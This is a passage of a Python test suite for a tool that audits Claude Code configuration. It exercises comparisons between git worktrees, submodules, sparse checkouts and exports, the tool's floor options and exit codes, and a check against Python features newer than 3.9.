        self.write(".claude-plugin/marketplace.json", json.dumps({"name": "shop", "owner": {"name": "shop"}, "plugins": [
            {"name": f"shop-{n}", "source": f"./plugins/{n}"} for n in ("orders", "refunds")]}), trees=("head",))
        self.commit()
        self.write("src/refunds.py", "WINDOW = 30\n", trees=("head",))
        self.commit()
        self.worktree("HEAD^")
        self.git("submodule", "deinit", "-q", "-f", "--all")
        self.assert_not_compared("unreadable", "head")
        with mock.patch.dict(os.environ, GIT_CONFIG_COUNT="1", GIT_CONFIG_KEY_0="protocol.file.allow",
                             GIT_CONFIG_VALUE_0="always"):
            self.follow(self.against()[1]["message"], 0)
            self.git("submodule", "update", "--init", at=self.base)
        self.assertEqual(self.against()[0], 0)

    def test_a_declared_submodule_when_gitmodules_is_not_on_disk(self) -> None:
        self.git("rm", "-r", "-q", "--cached", ".claude/skills")
        self.submodule(".claude/skills/shared")
        self.write("src/refunds.py", "WINDOW = 30\n", trees=("head",))
        self.commit()
        self.git("submodule", "deinit", "-q", "-f", "--all")
        self.git("sparse-checkout", "set", "--no-cone", "/.claude/", "/CLAUDE.md")
        self.worktree("HEAD^")
        self.git("sparse-checkout", "set", "--no-cone", "/.claude/", "/CLAUDE.md", at=self.base)
        with mock.patch.dict(os.environ, GIT_CONFIG_COUNT="1", GIT_CONFIG_KEY_0="protocol.file.allow",
                             GIT_CONFIG_VALUE_0="always"):
            for tree in ("base", "head"):
                self.assertFalse((self.tmp / tree / ".gitmodules").exists())
                self.assert_not_compared("unreadable", tree)
                message = self.against()[1]["message"]
                self.assertNotIn("--cached", message)
                self.follow(message, 0)
            self.assertEqual(self.against()[0], 0)

    def test_a_change_that_leaves_the_folder_alone(self) -> None:
        self.write("packages/shop-ui/CLAUDE.md", "# shop-ui\n", trees=("head",))
        self.commit()
        self.write("src/refunds.py", "WINDOW = 30\n", trees=("head",))
        self.commit()
        self.worktree("HEAD^")
        ui = "packages/shop-ui"
        rc, out = run("--root", self.head / ui, "--against", self.base / ui)
        self.assertEqual((rc, out["comparison"]["state"]), (0, "held"), out["comparison"])
        self.git("checkout", "-q", "--detach", "HEAD", at=self.base)
        self.git("checkout", "-q", self.git("rev-parse", "HEAD").strip(), at=self.base)
        rc, out = run("--root", self.head / ui, "--against", self.base / ui)
        self.assertEqual((rc, out["comparison"]["reason"]), (3, "identical-trees"))

    def export(self, commit: str) -> None:
        """The base as an archive leaves it: the files of `commit`, and no git."""
        self.worktree(commit)
        (self.base / ".git").unlink()

    def test_an_export_of_the_same_commit(self) -> None:
        self.export("HEAD")
        self.assert_not_compared("identical-trees")
        self.write("CLAUDE.md", CLAUDE_MD + IMPORT.format("refunds"), trees=("head",))
        self.assertEqual(self.against()[0], 1)

    def test_a_copy_of_a_repository_without_a_commit(self) -> None:
        shutil.copytree(self.head, self.base, ignore=shutil.ignore_patterns(".git"))
        shutil.move(self.head / ".git", self.tmp / "elsewhere")
        self.git("init", "-q")
        self.assert_not_compared("identical-trees")             # what git keeps for itself is no file of the tree

    def test_an_export_when_only_a_link_to_a_folder_changes(self) -> None:
        self.git("config", "core.symlinks", "true")
        self.write(".agents/skills/shop-pay/SKILL.md", skill("shop-pay", ""), trees=("head",))
        self.commit()
        link = self.head / ".claude/skills/shop-pay"
        try:
            os.symlink(Path("../../.agents/skills/shop-pay"), link)
        except OSError:
            self.skipTest("no symbolic links here")
        self.commit()
        self.export("HEAD^")
        rc, c = self.against()
        self.assertEqual((rc, [e["check"] for e in c["gone"]]), (0, ["48-agents-dir-skills"]), c)
        shutil.rmtree(self.base)
        self.git("worktree", "prune")
        link.unlink()
        self.commit()
        self.export("HEAD^")
        rc, c = self.against()
        self.assertEqual((rc, [e["check"] for e in c["new"]]), (1, ["48-agents-dir-skills"]), c)

    def test_an_export_when_only_a_submodule_moves(self) -> None:
        self.submodule("vendor/lib")
        self.git("commit", "-q", "--allow-empty", "-m", "more", at=self.head / "vendor/lib")
        self.commit()
        self.export("HEAD^")
        self.assertEqual(self.against()[0], 0)

    def test_a_link_to_the_same_repository_is_of_the_tree(self) -> None:
        # From a sub-folder, and from a plugin of a marketplace: what it leads to is compared. (`all` sorts first: Windows makes a link by what it leads to.)
        self.write("all/shop-pay/SKILL.md", skill("shop-pay", ""), trees=("head",))
        self.write("plugins/orders/.claude-plugin/plugin.json", '{"name": "orders"}', trees=("head",))
        for link in ("plugins/orders/skills/shop-pay", "plugins/ui/.claude/skills/shop-pay"):
            at = self.head / link
            at.parent.mkdir(parents=True)
            try:
                os.symlink(Path(os.path.relpath(self.head / "all/shop-pay", at.parent)), at)
            except OSError:
                self.skipTest("no symbolic links here")
        self.git("config", "core.symlinks", "true")
        self.commit()
        self.write("all/shop-pay/SKILL.md", skill("shop-pay"), trees=("head",))
        self.commit()
        self.worktree("HEAD^")
        for at in ("plugins/orders", "plugins/ui"):
            self.assertEqual(run("--root", self.head / at, "--against", self.base / at)[0], 1, at)
            run("--root", self.head / at, "--set-floor")
            self.assertEqual(run("--root", self.head / at, "--require-floor")[0], 0, at)

    def test_an_empty_commit(self) -> None:
        self.commit()
        self.worktree("HEAD^")
        self.assertEqual(self.against()[0], 0)

    def test_the_same_commit_twice(self) -> None:
        self.worktree("HEAD")
        self.assert_not_compared("identical-trees")
        self.write("report.xml", "<x/>", trees=("head",))
        self.assert_not_compared("identical-trees")
        self.write("CLAUDE.md", CLAUDE_MD + "Local.\n", trees=("head",))
        self.assertEqual(self.against()[0], 0, "a local change is a change")
        self.write("CLAUDE.md", CLAUDE_MD, trees=("head",))
        self.write(".claude/rules/shop.md", "Never log a card number.\n", trees=("head",))
        self.assertEqual(self.against()[0], 0, "so is a new rule")

    def test_the_same_commit_twice_with_other_line_endings(self) -> None:
        # The default on Windows: git writes CRLF in the base, and the head holds what a tool wrote.
        self.git("config", "core.autocrlf", "true")
        (self.head / "CLAUDE.md").write_bytes(CLAUDE_MD.encode())
        self.commit()
        self.worktree("HEAD")
        self.assertIn(b"\r\n", (self.base / "CLAUDE.md").read_bytes())
        self.assert_not_compared("identical-trees")
        for text in (CLAUDE_MD + "Local.\n", CLAUDE_MD.replace("make test", "make lint"), CLAUDE_MD[:-1]):
            (self.head / "CLAUDE.md").write_bytes(text.encode())
            self.assertEqual(self.against()[0], 0, "a local change is a change")

    def test_the_same_commit_twice_with_a_submodule(self) -> None:
        self.submodule("vendor/lib")
        self.git("submodule", "deinit", "-q", "-f", "--all")
        self.worktree("HEAD")
        self.assert_not_compared("identical-trees")

    def test_a_code_submodule_that_a_change_adds(self) -> None:
        self.submodule("agents")
        self.git("submodule", "deinit", "-q", "-f", "--all")
        self.worktree("HEAD^")
        self.assertEqual(self.against()[0], 0, "in neither tree, and a project's `agents/` is code")

    def test_a_sparse_checkout_of_the_configuration(self) -> None:
        self.write("src/refunds.py", "WINDOW = 30\n", trees=("head",))
        self.commit()
        self.git("sparse-checkout", "set", "--no-cone", "/CLAUDE.md", "/.claude/")
        self.worktree("HEAD^")
        self.assertEqual(self.against()[0], 0)

    def test_git_that_does_not_answer(self) -> None:
        self.write("packages/shop-ui/CLAUDE.md", "# shop-ui\n", trees=("head",))
        self.write("CLAUDE.md", CLAUDE_MD + "Other words.\n", trees=("head",))
        self.commit()
        self.worktree("HEAD^")
        run("--root", self.head, "--set-floor")
        self.assertEqual((self.against()[0], self.require_floor()[0]), (0, 0))
        with mock.patch.dict(os.environ, PATH=""):
            self.assertEqual(self.require_floor(), (3, "not_compared", "unreadable"))
        with mock.patch.dict(os.environ, GIT_TEST_ASSUME_DIFFERENT_OWNER="1",
                             GIT_CONFIG_NOSYSTEM="1",       # where a CI runner trusts every folder
                             GIT_CONFIG_GLOBAL=str(self.tmp / "gitconfig")):
            below = run("--root", self.head / "packages/shop-ui", "--require-floor")[1]["comparison"]
            self.assertEqual(below["reason"], "unreadable")
            self.follow(below["message"])                # names the repository, not the folder
            self.assertEqual(self.require_floor(), (0, "held", None))
            self.assert_not_compared("unreadable", "base")
            self.follow(self.against()[1]["message"])
            self.assertEqual(self.against()[0], 0)

    def test_a_stray_file_in_a_submodule_that_is_not_checked_out(self) -> None:
        self.submodule("libs/shop-code")
        self.git("submodule", "deinit", "-q", "-f", "--all")
        self.write("libs/shop-code/build/lib.o", "x", trees=("head",))
        self.worktree("HEAD^")
        run("--root", self.head, "--set-floor")
        self.assertEqual(run("--root", self.head, "--check-floor")[0], 0)
        self.assertEqual((self.against()[0], self.require_floor()[0]), (0, 0))

    def test_skills_in_a_submodule_that_is_not_checked_out(self) -> None:
        self.git("rm", "-rq", "--cached", ".claude/skills")
        other = self.tmp / "other"
        shutil.move(self.head / ".claude" / "skills", other)
        self.git("init", "-q", at=other)
        self.git("add", "-A", at=other)
        self.git("commit", "-q", "-m", "skills", at=other)
        self.git("submodule", "add", "-q", str(other), ".claude/skills")
        self.commit()
        run("--root", self.head, "--set-floor")
        self.assertEqual(run("--root", self.head, "--require-floor")[0], 0)
        self.git("submodule", "deinit", "-q", "-f", "--all")
        self.write(".claude/skills/stray.txt", "x", trees=("head",))      # a stray file is no checkout
        rc, out = run("--root", self.head, "--require-floor")
        self.assertEqual((rc, out["comparison"]["reason"]), (3, "unreadable"))
        (self.head / ".claude/skills/stray.txt").unlink()
        with mock.patch.dict(os.environ, GIT_CONFIG_COUNT="1", GIT_CONFIG_KEY_0="protocol.file.allow",
                             GIT_CONFIG_VALUE_0="always"):
            self.follow(out["comparison"]["message"], 0)
            self.assertEqual(self.require_floor(), (0, "held", None))
            self.write("src/refunds.py", "WINDOW = 30\n", trees=("head",))
            self.commit()
            self.worktree("HEAD^")
            self.assert_not_compared("unreadable", "base")
            self.follow(self.against()[1]["message"], 0)
            self.assertEqual(self.against()[0], 0)

    def test_a_sparse_checkout_without_the_configuration(self) -> None:
        self.write("src/refunds.py", "WINDOW = 30\n", trees=("head",))
        self.commit()
        self.worktree("HEAD^")
        self.git("sparse-checkout", "set", "--no-cone", "/src/", "/CLAUDE.md")
        self.assert_not_compared("unreadable", "head")
        self.follow(self.against()[1]["message"], 1)
        self.assertEqual(self.against()[0], 0)

    def test_two_exports_git_ignores(self) -> None:
        # git lists no file in either: two empty lists are not two equal trees.
        self.write(".gitignore", "build/\n", trees=("head",))
        self.commit()
        for name, text in (("a", CLAUDE_MD), ("b", CLAUDE_MD + IMPORT.format("refunds"))):
            (self.head / "build" / name).mkdir(parents=True)
            (self.head / "build" / name / "CLAUDE.md").write_text(text, encoding="utf-8")
        rc, out = run("--root", self.head / "build" / "b", "--against", self.head / "build" / "a")
        self.assertEqual((rc, out["comparison"]["state"]), (1, "regressed"), out["comparison"])


class OldestPython(unittest.TestCase):
    """The README says 3.9. One job runs this file on it, not the suite: what came later is looked for by name."""

    LATER = {"total", "pairwise", "bit_count", "batched", "hardlink_to", "is_junction", "UTC",
             "stdlib_module_names", "file_digest", "ExceptionGroup", "tomllib", "aiter", "anext"}

    def test_nothing_newer_is_used(self) -> None:
        plugin = HERE.parent
        files = [f for d in ("skills", "hooks") for f in (plugin / d).rglob("*.py")] + [plugin / "scripts" / "deadweight"]
        found = []
        for f in files:
            tree = ast.parse(f.read_text(encoding="utf-8"), feature_version=(3, 9))
            for node in ast.walk(tree):
                names = set()
                if isinstance(node, ast.Attribute):
                    names = {node.attr}
                elif isinstance(node, ast.Name):
                    names = {node.id} - {"total"}                    # a plain variable
                elif isinstance(node, (ast.Import, ast.ImportFrom)):
                    names = {a.name for a in node.names}
                elif isinstance(node, ast.Call) and isinstance(node.func, ast.Name):
                    late = {"zip": {"strict"}, "dataclass": {"slots", "kw_only"}}.get(node.func.id, set())
                    found += [f"{f.name}:{node.lineno} {k.arg}" for k in node.keywords if k.arg in late]
                found += [f"{f.name}:{node.lineno} {n}" for n in names & self.LATER]
        self.assertEqual(found, [])


class RequireFloor(Trees):
    """--check-floor keeps its exit codes; --require-floor fails on what it lets through."""

    def assert_state(self, reason: str, check_exit: int = 0) -> None:
        self.assertEqual(run("--root", self.head, "--check-floor")[0], check_exit)
        self.assertEqual(self.require_floor(), (3, "not_compared", reason))
        if reason.startswith(("no-floor", "floor-", "other-")):          # the way out they all give
            message = run("--root", self.head, "--require-floor")[1]["comparison"]["message"]
            self.assertIn("`--set-floor`", message)
            run("--root", self.head, "--set-floor")
            self.assertEqual(self.require_floor(), (0, "held", None))

    def floor(self, **changes) -> None:
        run("--root", self.head, "--set-floor")
        f = self.head / ".claude" / "audit" / "floor.json"
        f.write_text(json.dumps({**json.loads(f.read_text(encoding="utf-8")), **changes}), encoding="utf-8")

    def test_no_floor(self) -> None:
        self.assert_state("no-floor")

    def test_a_floor_of_another_auditor(self) -> None:
        self.floor(audit_sha="00000000", logic_sha="00000000")
        self.assert_state("other-auditor")

    def test_a_floor_in_a_newer_format(self) -> None:
        self.floor(schema=99)
        self.assert_state("floor-format")

    def test_a_damaged_floor(self) -> None:
        self.floor(errors=None)
        self.assert_state("floor-unreadable", check_exit=1)

    def test_a_floor_of_another_layout(self) -> None:
        self.floor(layout="plugin")
        self.assert_state("other-layout")

    def test_a_rise_the_vocabulary_may_explain(self) -> None:
        self.floor(audit_sha="00000000", vocabulary_sha="00000000", warnings=0)
        self.assert_state("other-vocabulary")
        self.floor(audit_sha="00000000", vocabulary_sha="00000000")
        rc, out = run("--root", self.head, "--require-floor")
        self.assertEqual((rc, out["comparison"]["state"]), (0, "held"))

    def test_the_configuration_is_gone(self) -> None:
        self.floor()
        shutil.rmtree(self.head / ".claude" / "skills")
        (self.head / "CLAUDE.md").unlink()
        self.assert_state("no-configuration")

    def test_a_check_that_stops(self) -> None:
        self.floor(warnings=5)
        boom = mock.Mock(side_effect=RuntimeError("forced"))
        boom.__name__ = "check_mcp"
        with mock.patch.object(registry, "check_mcp", boom):
            self.assert_state("check-crashed")

    def test_at_the_floor_and_above(self) -> None:
        self.floor()
        self.assertEqual(self.require_floor(), (0, "held", None))
        self.write("CLAUDE.md", CLAUDE_MD + IMPORT.format("refunds"), trees=("head",))
        self.assertEqual(self.require_floor(), (1, "regressed", None))
        self.assertEqual(run("--root", self.head, "--check-floor")[0], 1)

    def test_an_error_fails_check_floor_without_a_floor(self) -> None:
        self.assertEqual(run("--root", self.head, "--check-floor")[0], 0)
        self.write(".claude/settings.json", "{", trees=("head",))
        self.assertEqual(run("--root", self.head, "--check-floor")[0], 1)
        with contextlib.redirect_stdout(io.StringIO()) as text, self.assertRaises(SystemExit):
            main(["--help"])
        known = "floor.json is damaged or the audit has an ERROR"
        self.assertIn(known, " ".join(text.getvalue().split()))
        for name in ("SKILL.md", "references/audit-checklist.md"):
            page = HERE.parent / "skills/config-auditor" / name
            self.assertIn(known, page.read_text(encoding="utf-8").replace("`", ""), name)

    def test_check_floor_and_a_plain_run_use_nothing_new(self) -> None:
        self.floor()
        boom = mock.Mock(side_effect=RecursionError("forced"))
        new = [mock.patch.object(coverage, n, boom) for n, f in vars(coverage).items()
               if getattr(f, "__module__", "") == coverage.__name__ and callable(f)]
        new += [mock.patch.object(floor, n, boom) for n in ("unreadable", "reads_something", "plugins_read")]
        with contextlib.ExitStack() as stack:
            for patch in new:
                stack.enter_context(patch)
            for args in ([], ["--check-floor"], ["--set-floor"]):
                rc, out = run("--root", self.head, *args)
                self.assertEqual((rc, "comparison" in out), (0, False), args)
            self.assertEqual(self.require_floor(), (3, "not_compared", "crashed"))
        boom.assert_called()

    def test_the_short_option_of_0_42_still_works(self) -> None:
        self.assertEqual(run("--root", self.head, "--a"), run("--root", self.head, "--all"))
        with contextlib.redirect_stdout(io.StringIO()) as text:
            main(["--root", str(self.head), "--a"])
        with contextlib.redirect_stdout(io.StringIO()) as every:
            main(["--root", str(self.head), "--all"])
        self.assertEqual(text.getvalue(), every.getvalue())

    def test_a_file_name_that_is_not_utf_8_is_printed(self) -> None:
        name = ".agents/skills/caf\udce9/SKILL.md"           # as Python reads the byte E9
        entry = {"check": "48-agents-dir-skills", "severity": "WARN", "path": name, "count": 1, "messages": [name], "was": [name]}
        c = compare.TreeComparison("tree", "regressed", name, new=[entry], gone=[entry], changed=[entry],
                                   moved=[{**entry, "from": name}])
        out = io.TextIOWrapper(io.BytesIO(), encoding="utf-8")
        with contextlib.redirect_stdout(out):
            compare.print_verdict(c)
        out.flush()
        self.assertEqual(out.buffer.getvalue().decode("utf-8").count("caf\ufffd"), 10)

    def test_the_report_without_a_comparison_has_no_state(self) -> None:
        self.assertNotIn("comparison", run("--root", self.head)[1])


if __name__ == "__main__":
    unittest.main()
